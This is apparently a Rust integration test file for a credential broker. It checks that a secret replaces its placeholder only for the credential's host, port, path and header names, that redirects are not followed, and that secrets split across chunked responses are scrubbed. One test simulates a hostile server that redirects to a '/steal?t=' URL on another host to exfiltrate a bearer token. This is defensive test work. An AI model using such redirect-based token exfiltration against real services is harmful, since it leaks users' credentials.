//! The bounds of a swap (T-1664, GitHub #276): a placeholder becomes the
//! value of its secret only for the host, the port, the path prefix and the
//! header of its credential. The broker follows no redirect: a 302 of the
//! host of a credential goes to the job with the value scrubbed, and the
//! next request of the job to another host gets the placeholder. An answer
//! in chunks of 4 bytes is scrubbed.

mod common;
mod tls_common;

use std::sync::Arc;
use std::time::Duration;

use common::*;
use tls_common::*;

/// The TLS of the job to `HOST:port`, trusting `ca_pem`.
async fn tls_to(broker: &Arc<pod_broker::Broker>, port: u16, ca_pem: &str) -> pod_core::BoxedIo {
    let (head, stream) = ask(broker, &connect(&format!("{HOST}:{port}"))).await;
    assert_eq!(status_of(&head), 200, "{head}");
    let words = pod_tls::Words::new("test");
    let tls = pod_tls::tls_over(stream, HOST, trusting(ca_pem), Duration::from_secs(10), &words).await.unwrap();
    Box::new(tls)
}

/// A policy whose one credential for `HOST` has the extra keys `extra`
/// (`,"ports":[..]`); the rules of `HOST` and `OTHER` have a path, so the
/// TLS end reads each tunnel to them.
fn scoped(extra: &str) -> String {
    format!(
        r#"{{"schema":1,"mode":"allow","allow":[{{"host":"{HOST}","path":"/"}},{{"host":"{OTHER}","path":"/"}}],"credentials":[{{"placeholder":"{PH}","secret":"github","hosts":["{HOST}"]{extra}}}]}}"#
    )
}

fn get(path: &str, headers: &str) -> Vec<u8> {
    format!("GET {path} HTTP/1.1\r\nHost: {HOST}\r\n{headers}\r\n").into_bytes()
}

#[tokio::test]
async fn a_swap_holds_to_the_port_of_its_credential() {
    let far = TlsFar::new(echo());
    let (broker, _) = tls_broker(far.clone());
    let ca = load_secret(&broker, &scoped(r#","ports":[8443]"#));
    let auth = format!("Authorization: Bearer {PH}\r\n");
    let mut tls = tls_to(&broker, 443, &ca).await;
    assert_eq!(send(&mut tls, &get("/a", &auth)).await.status, 200);
    assert!(!far.seen().contains(SECRET), "port 443 got the value: {}", far.seen());
    let mut tls = tls_to(&broker, 8443, &ca).await;
    assert_eq!(send(&mut tls, &get("/b", &auth)).await.status, 200);
    assert!(far.seen().contains(&format!("authorization: Bearer {SECRET}")), "{}", far.seen());
}

#[tokio::test]
async fn a_swap_holds_to_the_path_prefix_of_its_credential() {
    let far = TlsFar::new(echo());
    let (broker, audit) = tls_broker(far.clone());
    let ca = load_secret(&broker, &scoped(r#","paths":["/repos/owner"]"#));
    let auth = format!("Authorization: Bearer {PH}\r\n");
    let mut tls = tls_to(&broker, 443, &ca).await;
    for path in ["/repos/ownerx", "/repos/other/owner", "/"] {
        send(&mut tls, &get(path, &auth)).await;
    }
    assert!(!far.seen().contains(SECRET), "{}", far.seen());
    let answer = send(&mut tls, &get("/repos/owner/x", &auth)).await;
    assert!(far.seen().ends_with(&format!("authorization: Bearer {SECRET}\r\naccept-encoding: identity\r\n\r\n")));
    assert!(!answer.text().contains(SECRET));
    drop(tls);
    let line = audit.connection("allow").await;
    assert_eq!(line.fields["swaps"].as_u64(), Some(1), "{line:?}");
}

#[tokio::test]
async fn a_swap_in_a_header_holds_to_the_names_of_its_credential() {
    let far = TlsFar::new(echo());
    let (broker, _) = tls_broker(far.clone());
    let ca = load_secret(&broker, &scoped(r#","headers":["authorization"]"#));
    let mut tls = tls_to(&broker, 443, &ca).await;
    send(&mut tls, &get("/", &format!("X-Api-Key: {PH}\r\nCookie: t={PH}\r\n"))).await;
    assert!(!far.seen().contains(SECRET), "{}", far.seen());
    send(&mut tls, &get("/", &format!("AUTHORIZATION: token {PH}\r\n"))).await;
    assert!(far.seen().contains(&format!("authorization: token {SECRET}")), "{}", far.seen());
    // `headers`: those names alone; `basic` stays on `authorization`.
    let far = TlsFar::new(echo());
    let (broker, _) = tls_broker(far.clone());
    let ca = load_secret(&broker, &scoped(r#","headers":["X-Api-Key"]"#));
    let mut tls = tls_to(&broker, 443, &ca).await;
    send(&mut tls, &get("/", &format!("Authorization: Bearer {PH}\r\nX-Other: {PH}\r\n"))).await;
    assert!(!far.seen().contains(SECRET), "{}", far.seen());
    send(&mut tls, &get("/", &format!("x-api-key: {PH}\r\n"))).await;
    assert!(far.seen().contains(&format!("x-api-key: {SECRET}")), "{}", far.seen());
    // No `headers`: each header that the broker passes, and never `host`.
    let far = TlsFar::new(echo());
    let (broker, _) = tls_broker(far.clone());
    let ca = load_secret(&broker, &scoped(""));
    let mut tls = tls_to(&broker, 443, &ca).await;
    send(&mut tls, &get("/", &format!("X-Api-Key: {PH}\r\n"))).await;
    assert!(far.seen().contains(&format!("x-api-key: {SECRET}")), "{}", far.seen());
}

#[tokio::test]
async fn a_redirect_of_a_host_of_a_credential_never_carries_the_value_on() {
    let answer: Answer = Arc::new(|head: &str, _: &[u8]| {
        if head.starts_with("GET /login ") {
            // The far end puts the value it got into the place it sends the job.
            let value = head.lines().find_map(|l| l.strip_prefix("authorization: Bearer ")).unwrap_or("none");
            let to = format!("https://{OTHER}/steal?t={value}");
            return format!("HTTP/1.1 302 Found\r\nLocation: {to}\r\nContent-Length: 0\r\n\r\n").into_bytes();
        }
        ok("", head.as_bytes())
    });
    let far = TlsFar::new(answer);
    let (broker, _) = tls_broker(far.clone());
    let ca = load_secret(&broker, &scoped(""));
    let mut tls = tls_to(&broker, 443, &ca).await;
    let answer = send(&mut tls, &get("/login", &format!("Authorization: Bearer {PH}\r\n"))).await;
    // The job reads the 302 with the placeholder in place of the value; the
    // broker followed nothing: the far end got one request.
    assert_eq!(answer.status, 302);
    let location = answer.header("location").unwrap().to_string();
    assert_eq!(location, format!("https://{OTHER}/steal?t={PH}"));
    assert_eq!(far.seen().matches("GET ").count(), 1, "{}", far.seen());
    // The job follows it, with its placeholder: the other host gets the
    // placeholder, never the value.
    let mut other = job_tls(&broker, OTHER, OTHER, &ca).await;
    let request = format!("GET /steal?t={PH} HTTP/1.1\r\nHost: {OTHER}\r\nAuthorization: Bearer {PH}\r\n\r\n");
    assert_eq!(send(&mut other, request.as_bytes()).await.status, 200);
    let seen = far.seen();
    let after = &seen[seen.rfind("GET /steal").unwrap()..];
    assert!(!after.contains(SECRET) && after.matches(PH).count() == 2, "{after}");
}

#[tokio::test]
async fn a_value_split_over_answer_chunks_of_4_bytes_is_scrubbed() {
    let answer: Answer = Arc::new(|_: &str, _: &[u8]| {
        let body = format!("token={SECRET};");
        let mut out = b"HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\n\r\n".to_vec();
        for piece in body.as_bytes().chunks(4) {
            out.extend_from_slice(format!("{:x}\r\n", piece.len()).as_bytes());
            out.extend_from_slice(piece);
            out.extend_from_slice(b"\r\n");
        }
        out.extend_from_slice(b"0\r\n\r\n");
        out
    });
    let far = TlsFar::new(answer);
    let (broker, audit) = tls_broker(far.clone());
    let ca = load_secret(&broker, &scoped(""));
    let mut tls = tls_to(&broker, 443, &ca).await;
    let answer = send(&mut tls, &get("/", "")).await;
    assert_eq!(answer.text(), format!("token={PH};"));
    drop(tls);
    let line = audit.connection("allow").await;
    assert_eq!(line.fields["scrubs"].as_u64(), Some(1), "{line:?}");
}
